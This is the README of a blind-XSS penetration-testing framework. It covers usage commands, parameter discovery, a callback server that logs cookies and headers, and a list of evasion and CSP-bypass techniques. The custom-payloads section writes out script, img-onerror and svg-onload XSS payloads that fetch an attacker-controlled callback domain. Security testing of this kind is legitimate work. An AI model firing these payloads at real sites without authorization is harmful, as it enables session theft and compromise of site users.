# 🎯 Advanced Blind XSS Testing Framework

A professional-grade, production-ready tool for ethical security testing of web applications for blind XSS vulnerabilities.

## ⚠️ Legal Disclaimer

**THIS TOOL IS FOR AUTHORIZED SECURITY TESTING ONLY**

Using this tool against systems you do not own or have explicit written permission to test is **ILLEGAL** and may result in:
- Criminal prosecution
- Civil liability
- Federal computer fraud charges

By using this tool, you agree to:
- Only test systems you own or have written authorization to test
- Comply with all applicable laws and regulations
- Take responsibility for your actions

## 🚀 Features

### Core Capabilities
- **🔍 Multi-Tool Parameter Discovery**
  - Arjun integration for intelligent parameter discovery
  - FFUF integration for high-speed fuzzing
  - Custom mutation testing to confirm parameters
  - Automated aggregation of results from all techniques

- **💉 Advanced Payload Generation**
  - 60+ sophisticated XSS vectors
  - Character encoding evasion (hex, unicode, octal)
  - String obfuscation techniques
  - CSP bypass attempts
  - Base conversion tricks (base36, base64)
  - Template literal exploitation
  - Polyglot payloads for multiple contexts

- **🎯 Comprehensive Injection Testing**
  - Multiple HTTP methods (GET, POST, PUT, PATCH, DELETE, OPTIONS, HEAD, TRACE)
  - JSON API support
  - Header injection
  - Cookie injection
  - Parameter injection
  - Multipart form data

- **📡 Built-in Callback Server**
  - Full HTTP server with logging
  - Detailed hit tracking
  - Source IP tracking
  - User-Agent logging
  - Cookie extraction
  - Header analysis

- **📊 Professional Reporting**
  - HTML reports with statistics
  - JSON export of all data
  - CSV-compatible formats
  - Detailed test results
  - Success rate analysis

- **🛡️ Security & Performance**
  - Configurable rate limiting
  - Thread pool management
  - Proxy support (Burp Suite compatible)
  - SSL/TLS verification control
  - Request retry logic
  - Graceful error handling

## 📋 Requirements

### Python Dependencies
```bash
pip install requests urllib3
```

### Optional Tools (for parameter discovery)
```bash
# Arjun (Python)
pip install arjun

# FFUF (Go)
go install github.com/ffuf/ffuf/v2@latest
```

## 🔧 Installation

```bash
# Clone or download
git clone https://github.com/yourusername/bxss-framework.git
cd bxss-framework

# Install Python dependencies
pip install -r requirements.txt

# Make executable
chmod +x bxss_advanced.py

# Run
python bxss_advanced.py --help
```

## 📖 Usage

### Basic Examples

#### 1. Test Single Target with Known Parameters
```bash
python bxss_advanced.py \
  --target https://example.com/contact \
  --params "name,email,message" \
  --callback-domain your.xss.ht \
  --methods POST
```

#### 2. Auto-Discover Parameters
```bash
python bxss_advanced.py \
  --target https://example.com/form \
  --fuzz-params \
  --callback-domain your.xss.ht
```

#### 3. Test Multiple Targets with Local Callback
```bash
python bxss_advanced.py \
  --urls-file targets.txt \
  --listen \
  --port 9000 \
  --params "q,search,query"
```

#### 4. API Testing with JSON
```bash
python bxss_advanced.py \
  --target https://api.example.com/v1/feedback \
  --json \
  --params "comment,feedback" \
  --callback-domain your.xss.ht \
  --methods POST,PUT
```

#### 5. Advanced Testing with Proxy
```bash
python bxss_advanced.py \
  --target https://example.com \
  --fuzz-params custom_params.txt \
  --callback-domain your.xss.ht \
  --proxy http://127.0.0.1:8080 \
  --threads 10 \
  --verbose
```

#### 6. Header Injection Testing
```bash
python bxss_advanced.py \
  --target https://example.com \
  --headers "User-Agent,Referer,X-Forwarded-For" \
  --callback-domain your.xss.ht \
  --methods GET,POST
```

#### 7. Custom Payloads with Obfuscation
```bash
python bxss_advanced.py \
  --target https://example.com/feedback \
  --payloads-file custom_payloads.txt \
  --obfuscate-domain \
  --params "message" \
  --listen \
  --callback-domain your.xss.ht
```

### Advanced Examples

#### Full-Scale Assessment
```bash
python bxss_advanced.py \
  --urls-file targets.txt \
  --fuzz-params \
  --payloads-dir ./payloads/ \
  --methods "GET,POST,PUT,PATCH" \
  --json \
  --encode \
  --obfuscate-domain \
  --listen \
  --port 8080 \
  --threads 20 \
  --delay 0.5 \
  --proxy http://127.0.0.1:8080 \
  --timeout 15 \
  --verbose
```

#### API Endpoint Testing
```bash
python bxss_advanced.py \
  --target https://api.example.com/v2/users \
  --json \
  --params "username,email,bio,description" \
  --methods POST,PUT,PATCH \
  --callback-domain your.xss.ht \
  --threads 10
```

## 📁 File Formats

### targets.txt (URLs File)
```
https://example.com/contact
https://example.com/feedback
https://example.com/api/submit
https://test.example.com/form
```

### common_params.txt (Parameter Wordlist)
```
name
email
message
comment
feedback
description
bio
content
body
text
input
query
search
q
```

### headers.txt (Header Names)
```
User-Agent
Referer
X-Forwarded-For
X-Real-IP
X-Originating-IP
Cookie
Authorization
X-Custom-Header
```

### custom_payloads.txt (Custom Payloads)
```
<script>fetch('//{callback_domain}/?id={uuid}')</script>
<img src=x onerror=fetch`//{callback_domain}/?id={uuid}`>
<svg/onload=fetch`//{callback_domain}/?id={uuid}`>
```

## 🎯 Payload Templates

The framework includes 60+ advanced XSS vectors covering:

### Basic Vectors
- Script tags with fetch
- Image onerror handlers
- SVG onload events
- Body/iframe events

### Evasion Techniques
- Hex encoding (`\x66\x65\x74\x63\x68`)
- Unicode encoding (`\u0066\u0065\u0074\u0063\u0068`)
- Octal encoding (`\146\145\164\143\150`)
- Base64 encoding with atob/btoa
- String concatenation
- RegExp source tricks
- Base36 conversion

### Advanced Techniques
- Template literals
- Tagged templates
- Dynamic function creation
- Constructor exploitation
- Prototype pollution chains
- WebSocket connections
- EventSource usage
- Service Worker registration

### CSP Bypasses
- Base tag injection
- Meta refresh
- Link prefetch
- Object/embed tags
- CSS import
- Mutation XSS (mXSS)

## 📊 Output Files

All results are saved to the `results/` directory:

- **`results_{timestamp}.json`** - Complete test results
- **`hits_{timestamp}.json`** - Callback hits data
- **`payloads_{timestamp}.json`** - Generated payloads
- **`report_{timestamp}.html`** - Visual HTML report

Logs are saved to the `logs/` directory:
- **`bxss_{timestamp}.log`** - Main application log
- **`callbacks_{timestamp}.log`** - Callback server log

## 🔍 Understanding Results

### Success Indicators
- ✅ **Callback hit** - Payload executed and called back
- 📊 **Status 200** - Request accepted
- ⚡ **Fast response** - Potential stored XSS
- 🔄 **Redirects** - May indicate processing

### Analysis Tips
1. **Check callback hits** - These are confirmed vulnerabilities
2. **Review response times** - Unusually slow responses may indicate processing
3. **Analyze status codes** - 200/201/202 often mean accepted input
4. **Examine error messages** - May reveal filtering or sanitization
5. **Test across contexts** - Different pages may have different protections

## 🛠️ Integration with Other Tools

### Burp Suite
```bash
# Route traffic through Burp for analysis
python bxss_advanced.py \
  --target https://example.com \
  --proxy http://127.0.0.1:8080 \
  --params "comment" \
  --callback-domain your.xss.ht
```

### XSS Hunter / XSS.ht
```bash
# Use your XSS Hunter domain as callback
python bxss_advanced.py \
  --target https://example.com \
  --callback-domain your-subdomain.xss.ht \
  --params "message"
```

### CI/CD Pipeline
```bash
#!/bin/bash
# Example CI/CD integration script

python bxss_advanced.py \
  --urls-file targets.txt \
  --fuzz-params \
  --callback-domain ci-testing.xss.ht \
  --json \
  > test-results.log

# Check for vulnerabilities
if grep -q "HIT!" test-results.log; then
  echo "⚠️ XSS vulnerability detected!"
  exit 1
fi
```

## 🔐 Best Practices

### Before Testing
1. ✅ Obtain written authorization
2. ✅ Define scope clearly
3. ✅ Set up monitoring/logging
4. ✅ Prepare incident response plan
5. ✅ Review terms of service

### During Testing
1. 🎯 Start with known parameters
2. 🎯 Use parameter discovery carefully
3. 🎯 Monitor for unintended impacts
4. 🎯 Respect rate limits
5. 🎯 Document all findings

### After Testing
1. 📝 Generate comprehensive reports
2. 📝 Provide remediation guidance
3. 📝 Clean up test data
4. 📝 Verify fixes
5. 📝 Archive evidence

## 🐛 Troubleshooting

### Arjun Not Found
```bash
pip install arjun
# Or install globally
sudo pip install arjun
```

### FFUF Not Found
```bash
# Install Go first: https://golang.org/dl/
go install github.com/ffuf/ffuf/v2@latest

# Ensure $GOPATH/bin is in PATH
export PATH=$PATH:$(go env GOPATH)/bin
```

### Callback Server Won't Start
```bash
# Check if port is already in use
lsof -i :9000

# Use different port
python bxss_advanced.py --listen --port 8888
```

### SSL/TLS Errors with Proxy
```bash
# Disable SSL verification (use only with trusted proxies)
# Already handled automatically when --proxy is used
python bxss_advanced.py --proxy http://127.0.0.1:8080
```

### No Callbacks Received
1. Verify callback domain is accessible
2. Check firewall rules
3. Test callback URL manually
4. Review payload formatting
5. Check target's output encoding

## 📚 Advanced Topics

### Custom Payload Development

Create context-specific payloads for:
- HTML context: `<script>`, `<img>`, `<svg>`
- JavaScript context: `';alert(1);//`
- URL context: `javascript:alert(1)`
- CSS context: `</style><script>`
- Attribute context: `" onload="alert(1)`

### Parameter Discovery Techniques

1. **Dictionary-based**: Use common parameter names
2. **Analysis-based**: Extract from JavaScript/HTML
3. **Mutation-based**: Test variants of known params
4. **Behavioral**: Detect by response changes

### Callback Domain Setup

#### Using XSS Hunter
1. Sign up at xss.ht
2. Get your subdomain
3. Use as `--callback-domain your-subdomain.xss.ht`

#### Self-Hosted Callback
1. Set up server with public IP
2. Configure DNS A record
3. Run with `--listen --port 80`
4. Use ngrok for testing: `ngrok http 9000`

### Rate Limiting & Ethics

```python
# Adjust these based on target capacity
--threads 5      # Lower for production systems
--delay 0.5      # Increase for slow systems
--timeout 10     # Reasonable timeout
```

## 🤝 Contributing

Contributions are welcome! Please:

1. Fork the repository
2. Create a feature branch
3. Add tests for new features
4. Submit a pull request

### Areas for Contribution
- New payload vectors
- Additional evasion techniques
- Performance improvements
- Bug fixes
- Documentation improvements

## 📄 License

MIT License - See LICENSE file for details

## 🙏 Acknowledgments

- Inspired by Third-Eye and other blind XSS tools
- Built on the shoulders of the security research community
- Thanks to all contributors and testers

## 📞 Support & Contact

- **Issues**: GitHub Issues
- **Security**: security@example.com (for responsible disclosure)
- **Documentation**: See Wiki for more details

## 🔄 Changelog

### Version 2.0.0
- Complete rewrite with modular architecture
- Added multi-tool parameter discovery
- Enhanced payload generation (60+ vectors)
- Improved callback server with detailed logging
- HTML report generation
- Better error handling and logging
- Thread pool management
- Proxy support improvements

---

**Remember: With great power comes great responsibility. Test ethically!** 🔐
